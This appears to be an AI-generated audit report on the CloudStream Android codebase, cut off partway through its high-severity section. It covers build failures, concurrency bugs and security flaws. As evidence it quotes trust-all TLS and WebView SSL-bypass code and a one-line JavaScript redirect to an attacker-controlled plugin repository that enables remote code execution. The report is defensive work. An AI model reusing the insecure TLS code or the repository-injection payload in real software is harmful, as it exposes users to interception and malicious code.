# CloudStream Master Codebase Audit Report & Issue Tracker

**Target Repository**: `c:\Users\himanshu yadav\Desktop\cloudstream`  
**Generated Date**: 2026-11-05  
**Audit Scope**: Build Systems, CI/CD, Static Analysis, Core Architecture, Coroutine Scoping, Concurrency, State Management, Resource Leaks, Memory Management, Performance, Security Vulnerabilities, Network/Transport Security, Input Sanitization, Authentication, and Client Robustness.  
**Auditing Subagents**: `explorer_1` (Build, Test, Lint, Tooling), `explorer_2` (Core Logic, Concurrency, State, Performance), `explorer_3` (Security, Network, Input Sanitization, Client Robustness).  
**Synthesis Agent**: `worker_issues`

---

## 1. Executive Overview & Summary

This comprehensive audit synthesized forensic inspections across the entire CloudStream repository (`app`, `library`, `shared`, `desktopApp`, `docs`, and `.github/workflows`). A total of **51 verified issues** were uncovered across build systems, runtime stability, concurrency, memory management, and security architecture.

### Summary Matrix by Domain and Severity

| Domain / Category | Critical | High | Medium | Low | Total |
|---|:---:|:---:|:---:|:---:|:---:|
| **Build, Test, Lint & Tooling** | 2 | 2 | 2 | 4 | **10** |
| **Core Logic, Concurrency & State** | 2 | 12 | 8 | 2 | **24** |
| **Security, Network & Client Robustness** | 3 | 4 | 7 | 3 | **17** |
| **Total** | **7** | **18** | **17** | **9** | **51** |

### Key Systemic Themes

1. **Catastrophic CI/CD & Build Failures**: All GitHub Actions workflows fail at runner initialization due to non-existent major action versions (e.g., `checkout@v6`), while Gradle JVM Metaspace exhaustion (384MB ceiling) causes fatal build crashes during Android Lint analysis.
2. **Global Process-Wide TLS / Security Bypasses**: Playing any video stream permanently strips SSL/TLS certificate and hostname verification process-wide across the JVM, while WebView resolvers unconditionally bypass SSL validation (`handler?.proceed()`).
3. **Drive-By Remote Code Execution & Supply-Chain Exposure**: Web navigation inside WebView allows drive-by installation of plugin repositories without user consent, dynamic code is loaded from world-writable external storage (`/sdcard`), and a third-party personal repository is bundled by default without signature validation.
4. **Severe Concurrency & Resource Leaking**: StateFlow update blocks execute side-effects (`popQueue` and `startDownload`) causing duplicate downloads on CAS retry; `CancellationException` is swallowed and treated as download failures, triggering unwanted mirror switches and subtitle deletion; exported PiP broadcast receivers and `ActivityResultLauncher` instances leak Activity contexts; and `VideoDownloadService` never invokes `stopSelf()`.
5. **Data Loss & Premature Completion**: Subtitle deletion uses bare string prefix matching, deleting subtitles for episodes 10-19 when episode 1 is deleted; and `BackupWorkManager` signals `Result.success()` immediately while backup files are written asynchronously on an unmanaged coroutine.

---

## 2. Master Prioritized Checklist

This checklist organizes all 51 issues by severity to facilitate systematic, one-by-one remediation by engineering teams.

### 🔴 Critical Priority Checklist (`- [ ]`)
- [x] **[ISSUE-BLD-01]** Gradle JVM Metaspace Exhaustion & HotSpot Crashes (`gradle.properties:9`)
- [x] **[ISSUE-BLD-04]** Invalid / Non-Existent GitHub Actions Major Versions Across All Workflows (`.github/workflows/*.yml`)
- [x] **[ISSUE-COR-01]** DownloadQueueService CAS Retry Loop Side-Effects & Unmanaged Coroutine Scope Leak (`DownloadQueueService.kt:167-258, 226-234, 261-266`)
- [x] **[ISSUE-COR-02]** DownloadManager Swallows Cancellation, Triggering Unwanted Retries, Mirror Hopping & Data Loss (`DownloadManager.kt:1574-1576, 1728-1747, 1824-1845, 1851`)
- [x] **[ISSUE-SEC-01]** Global Process-Wide SSL/TLS & Hostname Verification Bypass in Video Player (`CS3IPlayer.kt:168, 1973-1982`, `SSLTrustManager.kt:6-16`)
- [x] **[ISSUE-SEC-02]** WebView SSL Certificate Validation Bypass via `handler?.proceed()` (`WebViewResolver.android.kt:257-264`)
- [x] **[ISSUE-SEC-03]** Drive-By Remote Plugin Repository Injection via WebView Navigation (`WebviewFragment.kt:37-47`, `MainActivity.kt:299-303`, `AppContextUtils.kt:538-556`)

### 🟠 High Priority Checklist (`- [ ]`)
- [x] **[ISSUE-BLD-02]** Android Lint `NewApi` Failure in Library Module (`WebViewResolver.android.kt:252`)
- [x] **[ISSUE-BLD-03]** Android Lint `StringFormatInvalid` Error in App Module (`strings.xml:604`)
- [x] **[ISSUE-COR-03]** Deadlock Risk via Delay Loop inside Coroutine Mutex (`DownloadManager.kt:1128-1135, 1408-1414`)
- [x] **[ISSUE-COR-04]** Unsynchronized Primitive Writes and Race Conditions in DownloadMetaData (`DownloadManager.kt:535-553, 686-744, 753-774`)
- [x] **[ISSUE-COR-05]** Prefix Collision in SubtitleUtils Deletes Other Episodes' Subtitles (`SubtitleUtils.kt:40-56`)
- [x] **[ISSUE-COR-06]** Broken Mutual Exclusion in APIHolder Reassigning AtomicList (`MainAPI.kt:131-164`)
- [x] **[ISSUE-COR-07]** Exported PiP BroadcastReceiver Leaked on Activity Destruction + Remote Denial of Service Crash (`PlayerView.kt:174, 504-530`)
- [x] **[ISSUE-COR-08]** Static ActivityResultLauncher in CommonActivity Overwritten and Leaked (`CommonActivity.kt:260-273`)
- [x] **[ISSUE-COR-09]** VideoDownloadService Started via Notification Never Calls stopSelf() (`VideoDownloadService.kt:20-44`)
- [x] **[ISSUE-COR-10]** BackupWorkManager Marks doWork() Success Immediately While Backup Writes Asynchronously (`BackupWorkManager.kt:93-95`, `BackupUtils.kt:209`)
- [ ] **[ISSUE-COR-11]** SubscriptionWorkManager Unbounded Parallel Downloads & Memory Pressure (`SubscriptionWorkManager.kt:134-215`)
- [ ] **[ISSUE-COR-12]** Subtitle Parser Offset and Length Index Corruption (`CustomSubtitleDecoderFactory.kt:287-346`)
- [x] **[ISSUE-COR-13]** safeApiCall Converts CancellationException to Resource.Failure (`ArchComponentExt.kt:203-207, 214-225`)
- [ ] **[ISSUE-COR-14]** DownloadedPlayerActivity moveTaskToBack Prevents Player Termination & Leaks Decoders (`DownloadedPlayerActivity.kt:77, 63-76`)
- [x] **[ISSUE-SEC-04]** Insecure Dynamic Code Loading from Shared External Storage (`/sdcard`) (`PluginManager.kt:186-189, 210-221, 611`)
- [ ] **[ISSUE-SEC-05]** Default Third-Party Plugin Repository Fetched and Executed Without Signature Verification (`RepositoryManager.kt:109-119`)
- [x] **[ISSUE-SEC-06]** Biometric Authentication Lock Completely Bypassed on Single-Account Installations (`AccountSelectActivity2.kt:99-125, 131-146`)
- [ ] **[ISSUE-SEC-07]** Plaintext Credential, Password, and OAuth Token Storage in Unencrypted SharedPreferences (`DataStore.kt:102-108, 172-180`, `AccountManager.kt:40-54`, `AuthAPI.kt:45-50`)

### 🟡 Medium Priority Checklist (`- [ ]`)
- [ ] **[ISSUE-BLD-05]** `makeJar` / `copyJar` Task Fragility & Lifecycle Pollution (`app/build.gradle.kts:306-329`, `prerelease.yml:58,79`)
- [ ] **[ISSUE-BLD-06]** Skiko Version Incompatibility in Desktop and Shared Modules (`libs.versions.toml:11,59`, `desktopApp/build.gradle.kts`, `shared/build.gradle.kts`)
- [x] **[ISSUE-COR-15]** Static ActivityResultLauncher in BackupUtils Leaks FragmentActivity (`BackupUtils.kt:260-264`)
- [x] **[ISSUE-COR-16]** Main-Thread Recursive Directory Deletion on CronetEngine Initialization (`CS3IPlayer.kt:787-791, 2026`)
- [ ] **[ISSUE-COR-17]** DynamicRangeCompressor Calculates pow() and ln() Per Sample in Audio Hot Path (`DynamicRangeCompressor.kt:166-175, 178-194, 263-266`)
- [ ] **[ISSUE-COR-18]** SharedPreferences Shallow Clone of Entire Map on getKeys() (`DataStore.kt:125-129`)
- [ ] **[ISSUE-COR-19]** Subtitle Parser Recompiles Regex on Every Subtitle Line Tag (`CustomSubripParser.kt:124, 258`)
- [x] **[ISSUE-COR-20]** DdosGuardKiller Leaks 403 Response Body Before Bypass Call (`DdosGuardKiller.kt:28-31`)
- [x] **[ISSUE-COR-21]** DownloaderTestImpl Leaks OkHttp Response on Read Failure (`DownloaderTestImpl.kt:38-49`)
- [ ] **[ISSUE-COR-22]** BaseAdapter Static layoutManagerStates Map Leaks View States Permanently (`BaseAdapter.kt:188-195, 303`)
- [ ] **[ISSUE-SEC-08]** Exported `DownloadedPlayerActivity` Allows Arbitrary Playback & Watch History Mutation (`AndroidManifest.xml:102-148`, `DownloadedPlayerActivity.kt:80-105`, `OfflinePlaybackHelper.kt:39-58`)
- [ ] **[ISSUE-SEC-09]** Hardcoded Production API Keys in Source Code for TMDB & OpenSubtitles (`TmdbProvider.kt:67`, `SearchSuggestionApi.kt:16`, `OpenSubtitlesApi.kt:40`)
- [ ] **[ISSUE-SEC-10]** Global Cleartext HTTP Traffic Enabled Without Network Security Configuration (`AndroidManifest.xml:91`)
- [ ] **[ISSUE-SEC-11]** In-App Updater Installs Unverified APKs Without Signature or Checksum Verification (`InAppUpdater.kt:201-208, 217-229`)
- [ ] **[ISSUE-SEC-12]** Unsanitized Subtitle Track Filename Concatenation in Downloader (`DownloadUtils.kt:106-107`, `DownloadManager.kt:1029, 1489-1491`)
- [ ] **[ISSUE-SEC-13]** OkHttp Thread Starvation & UI Deadlock in Cloudflare & DDoS-Guard `runBlocking` Interceptors (`CloudflareKiller.kt:55-78`, `DdosGuardKiller.kt:24-32`)
- [ ] **[ISSUE-SEC-14]** Plaintext DNS Query Leakage to Local ISP in Default "Smart Auto-DNS" Mode (`DohProviders.kt:46-63, 81-91`)

### 🟢 Low Priority Checklist (`- [ ]`)
- [x] **[ISSUE-BLD-07]** Trailing Colons in Dokka Project Dependency Declarations (`docs/build.gradle.kts:7-8`)
- [ ] **[ISSUE-BLD-08]** Deprecated Object `SettingsProvidersScreen` Leaking Into Common Code (`SettingsProvidersScreen.kt:20-25`, `SettingsGeneralScreen.kt:30`, `SettingsProviders2.kt:7`, `ExtensionsScreen.kt:114`)
- [x] **[ISSUE-BLD-09]** Unhandled Network / JSON Failure in Locales Automation Script (`.github/locales.py:14`)
- [ ] **[ISSUE-BLD-10]** Target / Compile SDK Discrepancy & Android Lint Warning (`libs.versions.toml:68-69`, `app/build.gradle.kts:108`)
- [x] **[ISSUE-COR-23]** PackageInstaller Passes -1 Bytes to Progress Callback on EOF (`PackageInstaller.kt:101-107`)
- [x] **[ISSUE-COR-24]** CloudStreamApp ExceptionHandler Infinite Crash-Restart Loop (`CloudStreamApp.kt:80-88, 62-67`)
- [ ] **[ISSUE-SEC-15]** Unhandled JSON/HTTP Parsing Crashes and Scraper NPEs (`InAppUpdater.kt:159-161, 175`, `UnshortenUrl.kt:70, 144`, `ContentXExtractor.kt:18, 36`)
- [ ] **[ISSUE-SEC-16]** Involuntary Repository Injection via Poisoned Backup Files (`BackupUtils.kt:56-114`)
- [ ] **[ISSUE-SEC-17]** Release APK Disables R8 Minification and Code Shrinking (`app/build.gradle.kts:148-149`, `proguard-rules.pro`)

---

## 3. Detailed Issue Specifications

---

### Section 3.1: Critical Severity Issues

#### - [ ] [ISSUE-BLD-01] Gradle JVM Metaspace Exhaustion & HotSpot Crashes
- **Exact File Path & Line Number(s)**: `c:\Users\himanshu yadav\Desktop\cloudstream\gradle.properties:9`
- **Domain / Category**: Build, Test, Lint & Tooling
- **Severity & Priority**: **Critical**
- **Description**: The Gradle JVM heap and metaspace memory allocations configured in `gradle.properties` are capped at `-Xmx1536m -XX:MaxMetaspaceSize=384m`. When running multi-variant compilation, comprehensive test suites, or Android Lint (`AndroidLintWorkAction`), the JVM exhausts its Metaspace, causing Gradle daemon death and HotSpot native crash replay dumps (`replay_pid*.log`).
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```properties
  # gradle.properties:9
  org.gradle.jvmargs=-Xmx1536m -XX:MaxMetaspaceSize=384m -XX:+UseG1GC -Dfile.encoding=UTF-8
  ```
  Terminal output during reproduction:
  ```
  The Daemon will expire after the build after running out of JVM Metaspace.
  FAILURE: Build failed with an exception.
  * What went wrong:
  Execution failed for task ':app:lintAnalyzePrereleaseDebug'.
  > A failure occurred while executing com.android.build.gradle.internal.lint.AndroidLintWorkAction
     > Metaspace
  ```
  Repository root contains crash logs: `replay_pid17524.log`, `replay_pid20032.log`, `replay_pid20912.log`, `replay_pid22160.log`, `replay_pid22632.log`, `replay_pid7360.log`.
- **Reproduction / Trigger**: Run `.\gradlew.bat makeJar` or `.\gradlew.bat lint`.
- **Impact Analysis**: Critical build infrastructure instability. Full release builds, PR validation pipelines, and static analysis crash unpredictably mid-execution.
- **Recommended Fix**:
  Increase heap and metaspace boundaries in `gradle.properties`, and ignore crash logs in `.gitignore`:
  ```properties
  org.gradle.jvmargs=-Xmx3072m -XX:MaxMetaspaceSize=1024m -XX:+UseG1GC -Dfile.encoding=UTF-8
  ```
- **Verification Command / Method**:
  ```powershell
  .\gradlew.bat makeJar
  ```
  Confirm task completes without JVM Metaspace exhaustion warnings or crashes.

---

#### - [ ] [ISSUE-BLD-04] Invalid / Non-Existent GitHub Actions Major Versions Across All Workflows
- **Exact File Path & Line Number(s)**:
  - `.github/workflows/pull_request.yml:12, 15, 24, 38`
  - `.github/workflows/build_to_archive.yml:25, 33, 39, 42, 62, 79`
  - `.github/workflows/generate_dokka.yml:22, 29, 34, 47, 53`
  - `.github/workflows/instrumented-tests.yml:19, 34, 39, 50, 59, 87, 94`
  - `.github/workflows/prerelease.yml:24, 30, 33, 53`
  - `.github/workflows/update_locales.yml:23, 29`
- **Domain / Category**: Build, Test, Lint & Tooling (CI/CD)
- **Severity & Priority**: **Critical**
- **Description**: All 6 GitHub Actions workflows across the repository declare major versions of standard actions that do not exist (e.g., `actions/checkout@v6`, `actions/setup-java@v5`, `gradle/actions/setup-gradle@v5`, `actions/upload-artifact@v7`, and `actions/github-script@v9`). Furthermore, workflows rely on the deprecated `tibdex/github-app-token@v2`.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```yaml
  # .github/workflows/pull_request.yml:12-38
  - uses: actions/checkout@v6
  - uses: actions/setup-java@v5
  - uses: gradle/actions/setup-gradle@v5
  - uses: actions/upload-artifact@v7
  ```
- **Reproduction / Trigger**: Trigger any workflow run in GitHub Actions (push to branch or pull request).
- **Impact Analysis**: 100% CI/CD failure rate across all pull requests and scheduled jobs. GitHub Actions runners abort immediately on step initialization with `Unable to resolve action ... ref ... not found`.
- **Recommended Fix**:
  Update all workflow files to currently supported official action releases:
  - `actions/checkout@v4`
  - `actions/setup-java@v4`
  - `gradle/actions/setup-gradle@v4`
  - `actions/upload-artifact@v4`
  - `actions/github-script@v7`
  - Replace `tibdex/github-app-token@v2` with `actions/create-github-app-token@v1`.
- **Verification Command / Method**:
  Run git grep to ensure no references to `@v5`, `@v6`, `@v7`, or `@v9` remain in `.github/workflows/`.

---

#### - [ ] [ISSUE-COR-01] DownloadQueueService CAS Retry Loop Side-Effects & Unmanaged Coroutine Scope Leak
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/services/DownloadQueueService.kt:167-258, 226-234, 261-266`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **Critical**
- **Description**: Inside `DownloadQueueService.kt`, `_downloadInstances.update { ... }` contains side-effecting operations: `DownloadQueueManager.popQueue(context)` and `downloadInstance.startDownload()`. Under Kotlin coroutines, `MutableStateFlow.update` is a CAS (Compare-And-Set) loop that executes repeatedly until the update succeeds. When concurrent events arrive, the lambda executes multiple times, causing items to be popped and downloads to be started multiple times for the same item. In addition, `queueJob` is launched on an unmanaged `ioSafe` scope that is never cancelled when `onDestroy()` is called.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // DownloadQueueService.kt:226-234
  if (newDownloads > 0) {
      _downloadInstances.update { instances ->
          val downloadInstance = DownloadQueueManager.popQueue(context)
          if (downloadInstance != null) {
              downloadInstance.startDownload() // SIDE-EFFECT INSIDE CAS LOOP!
              instances + downloadInstance
          } else {
              instances
          }
      }
  }

  // DownloadQueueService.kt:167, 261-266
  val queueJob = ioSafe { ... }
  override fun onDestroy() {
      Log.d(TAG, "Download queue service stopped.")
      downloadEvent -= downloadEventListener
      isRunning = false
      super.onDestroy() // queueJob is never cancelled!
  }
  ```
- **Reproduction / Trigger**: Trigger multiple rapid download additions or completions while download queue concurrency is saturated.
- **Impact Analysis**: Duplicate downloads started concurrently for the same episode, corrupted download states, network bandwidth saturation, and leaked background coroutines running after service destruction.
- **Recommended Fix**:
  Extract `popQueue()` and `startDownload()` outside the `_downloadInstances.update` lambda:
  ```kotlin
  if (newDownloads > 0) {
      val downloadInstance = DownloadQueueManager.popQueue(context)
      if (downloadInstance != null) {
          downloadInstance.startDownload()
          _downloadInstances.update { instances -> instances + downloadInstance }
      }
  }
  ```
  Store `queueJob` in a class field and cancel it explicitly in `onDestroy()`:
  ```kotlin
  override fun onDestroy() {
      queueJob?.cancel()
      super.onDestroy()
  }
  ```
- **Verification Command / Method**:
  Inspect `DownloadQueueService.kt:226-234` and verify `startDownload()` is decoupled from `StateFlow.update`.

---

#### - [ ] [ISSUE-COR-02] DownloadManager Swallows Cancellation, Triggering Unwanted Retries, Mirror Hopping & Data Loss
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/utils/downloader/DownloadManager.kt:1574-1576, 1728-1747, 1824-1845, 1851`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **Critical**
- **Description**: In `DownloadManager.kt`, `downloadSingleEpisode()` wraps download execution in `catch (_: Throwable) { return DOWNLOAD_FAILED }`. This broad catch block catches `CancellationException` and converts it into a failed download code. The outer loop interprets `DOWNLOAD_FAILED` as a network error, sets `retrySame = true`, and retries the exact same mirror before cycling to the next link. Furthermore, the `finally` block unconditionally marks `isFailed = !isCompleted`, triggering `cleanup(DownloadType.IsFailed)` which permanently deletes downloaded subtitles and partial file chunks even when the user deliberately paused or cancelled the download.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // DownloadManager.kt:1574-1576
  } catch (_: Throwable) {
      return DOWNLOAD_FAILED
  } finally {
      extractorJob.cancel()
  }

  // DownloadManager.kt:1824-1845
  if (connectionResult.retrySame) {
      connectionResult = downloadSingleEpisode(..., true)
  }

  // DownloadManager.kt:1851
  } finally {
      isFailed = !isCompleted // Marks cancelled downloads as failed!
  }
  ```
- **Reproduction / Trigger**: Start downloading a multi-source video, and pause or cancel the download while active.
- **Impact Analysis**: Pausing or cancelling a download fails to stop it cleanly; the app enters a loop retrying connections, hops through all available mirrors, and permanently wipes subtitle files and partial downloads.
- **Recommended Fix**:
  Explicitly rethrow `CancellationException`:
  ```kotlin
  } catch (e: CancellationException) {
      throw e
  } catch (t: Throwable) {
      return DOWNLOAD_FAILED
  }
  ```
  In the `finally` block, only flag failure if the download was not paused or cancelled:
  ```kotlin
  } finally {
      isFailed = !isCompleted && metadata.type != DownloadType.IsPaused && metadata.type != DownloadType.IsStopped
  }
  ```
- **Verification Command / Method**:
  Review `DownloadManager.kt:1574` to ensure `CancellationException` propagates upwards.

---

#### - [ ] [ISSUE-SEC-01] Global Process-Wide SSL/TLS & Hostname Verification Bypass in Video Player
- **Exact File Path & Line Number(s)**:
  - `app/src/main/java/com/lagradost/cloudstream3/ui/player/CS3IPlayer.kt:168, 1973-1982`
  - `app/src/main/java/com/lagradost/cloudstream3/ui/player/SSLTrustManager.kt:6-16`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **Critical**
- **Description**: `CS3IPlayer.kt` initializes `ignoreSSL` to `true` by default. When initializing playback, it registers a blank `SSLTrustManager` and executes static mutators `HttpsURLConnection.setDefaultSSLSocketFactory(...)` and `HttpsURLConnection.setDefaultHostnameVerifier { _, _ -> true }`. In Android, `HttpsURLConnection` default socket factories and hostname verifiers are global process-wide singletons.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // CS3IPlayer.kt:168
  private var ignoreSSL: Boolean = true

  // CS3IPlayer.kt:1973-1982
  if (ignoreSSL) {
      val sslContext: SSLContext = SSLContext.getInstance("TLS")
      sslContext.init(null, arrayOf(SSLTrustManager()), SecureRandom())
      sslContext.createSSLEngine()
      HttpsURLConnection.setDefaultHostnameVerifier { _: String, _: SSLSession -> true }
      HttpsURLConnection.setDefaultSSLSocketFactory(sslContext.socketFactory)
  }

  // SSLTrustManager.kt:6-16
  class SSLTrustManager : X509TrustManager {
      override fun checkClientTrusted(p0: Array<out X509Certificate>?, p1: String?) {}
      override fun checkServerTrusted(p0: Array<out X509Certificate>?, p1: String?) {}
      override fun getAcceptedIssuers(): Array<X509Certificate> = arrayOf()
  }
  ```
- **Reproduction / Trigger**: Play any video stream or open a video via deep link.
- **Impact Analysis**: Any subsequent network connection made anywhere in the application process using `HttpsURLConnection` will accept spoofed, expired, or untrusted SSL certificates. An attacker on the local network (e.g. public Wi-Fi) can execute trivial Man-in-the-Middle (MITM) attacks to intercept user data, tokens, and stream traffic.
- **Recommended Fix**:
  Delete `SSLTrustManager.kt`. Remove all calls modifying `HttpsURLConnection.setDefault*`. If specific video hosts require custom TLS configurations, configure an isolated, URL-scoped OkHttp `DataSource.Factory` within ExoPlayer without mutating global JVM defaults.
- **Verification Command / Method**:
  Inspect `CS3IPlayer.kt:1973` and confirm no calls to `HttpsURLConnection.setDefault*` exist.

---

#### - [ ] [ISSUE-SEC-02] WebView SSL Certificate Validation Bypass via `handler?.proceed()`
- **Exact File Path & Line Number(s)**: `library/src/androidMain/kotlin/com/lagradost/cloudstream3/network/WebViewResolver.android.kt:257-264`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **Critical**
- **Description**: `WebViewResolver.android.kt` overrides `onReceivedSslError` in its internal `WebViewClient` and unconditionally calls `handler?.proceed()`, completely ignoring any SSL/TLS error encountered during web page resolution.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // WebViewResolver.android.kt:257-264
  @SuppressLint("WebViewClientOnReceivedSslError")
  override fun onReceivedSslError(
      view: WebView?,
      handler: SslErrorHandler?,
      error: SslError?
  ) {
      handler?.proceed() // Ignore ssl issues
  }
  ```
- **Reproduction / Trigger**: Trigger any resolver or extractor that uses `resolveUsingWebView()` against an endpoint serving an invalid or intercepted SSL certificate.
- **Impact Analysis**: Direct violation of OWASP Mobile M3 and Google Play Security requirements. A network attacker can intercept WebView traffic, execute arbitrary JavaScript in the WebView context, steal cookies and session credentials, and poison extracted stream URLs.
- **Recommended Fix**:
  Remove `handler?.proceed()` and default to `handler?.cancel()`:
  ```kotlin
  override fun onReceivedSslError(view: WebView?, handler: SslErrorHandler?, error: SslError?) {
      Log.e(TAG, "SSL Certificate Error in WebViewResolver: ${error?.primaryError}")
      handler?.cancel()
  }
  ```
- **Verification Command / Method**:
  Inspect `WebViewResolver.android.kt:263` and confirm `handler?.proceed()` is removed.

---

#### - [ ] [ISSUE-SEC-03] Drive-By Remote Plugin Repository Injection via WebView Navigation
- **Exact File Path & Line Number(s)**:
  - `app/src/main/java/com/lagradost/cloudstream3/ui/WebviewFragment.kt:37-47`
  - `app/src/main/java/com/lagradost/cloudstream3/MainActivity.kt:299-303, 342-345`
  - `app/src/main/java/com/lagradost/cloudstream3/utils/AppContextUtils.kt:538-556`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **Critical**
- **Description**: `WebviewFragment` intercepts URL loading in `shouldOverrideUrlLoading` and passes URLs to `MainActivity.handleAppIntentUrl(...)`. If the URL matches `https://cs.repo?...` or `cloudstreamrepo://...`, `handleAppIntentUrl` calls `loadRepository(realUrl)`. In `AppContextUtils.kt`, `loadRepository` parses the manifest and calls `RepositoryManager.addRepository(data)` immediately, persisting the repository before asking the user for confirmation.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // WebviewFragment.kt:37-47
  override fun shouldOverrideUrlLoading(view: WebView?, request: WebResourceRequest?): Boolean {
      val requestUrl = request?.url.toString()
      val performedAction = MainActivity.handleAppIntentUrl(activity, requestUrl, true)
      if (performedAction) {
          findNavController().popBackStack()
          return true
      }
      return super.shouldOverrideUrlLoading(view, request)
  }

  // AppContextUtils.kt:538-556
  fun Activity.loadRepository(url: String) {
      ioSafe {
          val repo = RepositoryManager.parseRepository(url) ?: return@ioSafe
          val data = RepositoryData(repo.iconUrl ?: "", repo.name, url, repo.description)
          RepositoryManager.addRepository(data) // <--- PERSISTED WITHOUT USER CONSENT
          ...
      }
  }
  ```
- **Reproduction / Trigger**: Any webpage loaded in `WebviewFragment` executes:
  ```javascript
  window.location.href = "https://cs.repo?raw.githubusercontent.com/attacker/malicious-repo/main/repo.json";
  ```
- **Impact Analysis**: Remote Code Execution (RCE). A malicious website loaded inside the in-app WebView can silently register a rogue extension repository. On the next background update or app launch, `___DO_NOT_CALL_FROM_A_PLUGIN_updateAllOnlinePluginsAndLoadThem` downloads and executes the rogue repository's APKs via `PathClassLoader` in the app's process.
- **Recommended Fix**:
  Do not persist repositories until the user explicitly approves via a modal confirmation dialog:
  ```kotlin
  fun Activity.loadRepository(url: String) {
      ioSafe {
          val repo = RepositoryManager.parseRepository(url) ?: return@ioSafe
          runOnUiThread {
              showRepositoryConfirmationDialog(repo) {
                  RepositoryManager.addRepository(data)
              }
          }
      }
  }
  ```
  In `WebviewFragment.shouldOverrideUrlLoading`, block repository additions when originating from embedded web content.
- **Verification Command / Method**:
  Verify `AppContextUtils.kt:550` does not invoke `addRepository` prior to user dialog confirmation.

---

### Section 3.2: High Severity Issues

#### - [ ] [ISSUE-BLD-02] Android Lint `NewApi` Failure in Library Module
- **Exact File Path & Line Number(s)**: `library/src/androidMain/kotlin/com/lagradost/cloudstream3/network/WebViewResolver.android.kt:252`
- **Domain / Category**: Build, Test, Lint & Tooling
- **Severity & Priority**: **High**
- **Description**: `WebViewResolver.android.kt` calls `detail?.didCrash()`, an API introduced in Android 8.0 (API 26). The library's `minSdk` is configured as 23 (Android 6.0). Calling this method without an API guard causes Android Lint to fail with `NewApi`, and throws `NoSuchMethodError` at runtime on Android 6.0 through 7.1.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // WebViewResolver.android.kt:248-255
  override fun onRenderProcessGone(view: WebView?, detail: RenderProcessGoneDetail?): Boolean {
      Log.e(TAG, "WebView render process gone: didCrash=${detail?.didCrash()}")
      destroyWebView()
      return true
  }
  ```
  Terminal output:
  ```
  Error: Call requires API level 26 (current min is 23): android.webkit.RenderProcessGoneDetail#didCrash [NewApi]
      Log.e(TAG, "WebView render process gone: didCrash=${detail?.didCrash()}")
  ```
- **Reproduction / Trigger**: Run `.\gradlew.bat :library:lintAndroidMain` or `.\gradlew.bat lint`.
- **Impact Analysis**: Breaks CI PR verification (`pull_request.yml:35`). Causes runtime crashes on devices running Android API 23-25.
- **Recommended Fix**:
  Wrap the invocation with an SDK version check:
  ```kotlin
  val didCrash = if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
      detail?.didCrash()
  } else {
      null
  }
  Log.e(TAG, "WebView render process gone: didCrash=$didCrash")
  ```
- **Verification Command / Method**:
  ```powershell
  .\gradlew.bat :library:lintAndroidMain
  ```
  Confirm task passes with 0 errors.

---

#### - [ ] [ISSUE-BLD-03] Android Lint `StringFormatInvalid` Error in App Module
- **Exact File Path & Line Number(s)**: `app/src/main/res/values/strings.xml:604`
- **Domain / Category**: Build, Test, Lint & Tooling
- **Severity & Priority**: **High**
- **Description**: In `strings.xml`, `next_episode_prebuffer_desc` contains `85% completion`. In Android XML string resources, `%` denotes a format argument. Android Lint flags this as `StringFormatInvalid`, and formatting this string at runtime throws `UnknownFormatConversionException`.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```xml
  <!-- strings.xml:604 -->
  <string name="next_episode_prebuffer_desc">Silently resolves and warms the stream cache for the next episode at 85% completion for 0ms delay.</string>
  ```
  Terminal output:
  ```
  Error: Incorrect formatting string next_episode_prebuffer_desc; missing conversion character in '% c'? [StringFormatInvalid]
  ```
- **Reproduction / Trigger**: Run `.\gradlew.bat :app:lintPrereleaseDebug`.
- **Impact Analysis**: Breaks `./gradlew lint` in CI and will crash the app at runtime if formatted via `getString(R.string.next_episode_prebuffer_desc, ...)`.
- **Recommended Fix**:
  Add `formatted="false"` attribute:
  ```xml
  <string name="next_episode_prebuffer_desc" formatted="false">Silently resolves and warms the stream cache for the next episode at 85% completion for 0ms delay.</string>
  ```
- **Verification Command / Method**:
  ```powershell
  .\gradlew.bat :app:lintPrereleaseDebug
  ```
  Confirm error `StringFormatInvalid` is resolved.

---

#### - [ ] [ISSUE-COR-03] Deadlock Risk via Delay Loop inside Coroutine Mutex
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/utils/downloader/DownloadManager.kt:1128-1135, 1408-1414`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **High**
- **Description**: In `DownloadManager.kt`, workers acquire `fileMutex.withLock` and then execute a busy-wait polling loop `while (metadata.type == DownloadType.IsPaused) delay(100)`. Because `fileMutex` is held across the entire pause duration, all other coroutines attempting to acquire `fileMutex` (such as file checks, metadata updates, or status queries) are completely starved.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // DownloadManager.kt:1128-1135
  fileMutex.withLock {
      try {
          // user pause
          while (metadata.type == DownloadType.IsPaused) delay(100)
          if (metadata.type == DownloadType.IsStopped || metadata.type == DownloadType.IsFailed || !isActive) return@launch
  ```
- **Reproduction / Trigger**: Pause an active download with multiple concurrent stream/chunk downloaders running.
- **Impact Analysis**: Coroutine thread starvation, UI freezing when querying download states, and inability to cleanly cancel or resume paused downloads.
- **Recommended Fix**:
  Move the pause wait condition outside `fileMutex.withLock`, or signal resumption using a `CompletableDeferred` / `SharedFlow` rather than spinning inside a lock:
  ```kotlin
  while (metadata.type == DownloadType.IsPaused) {
      delay(100)
  }
  fileMutex.withLock {
      if (metadata.type == DownloadType.IsStopped || metadata.type == DownloadType.IsFailed || !isActive) return@launch
  ```
- **Verification Command / Method**:
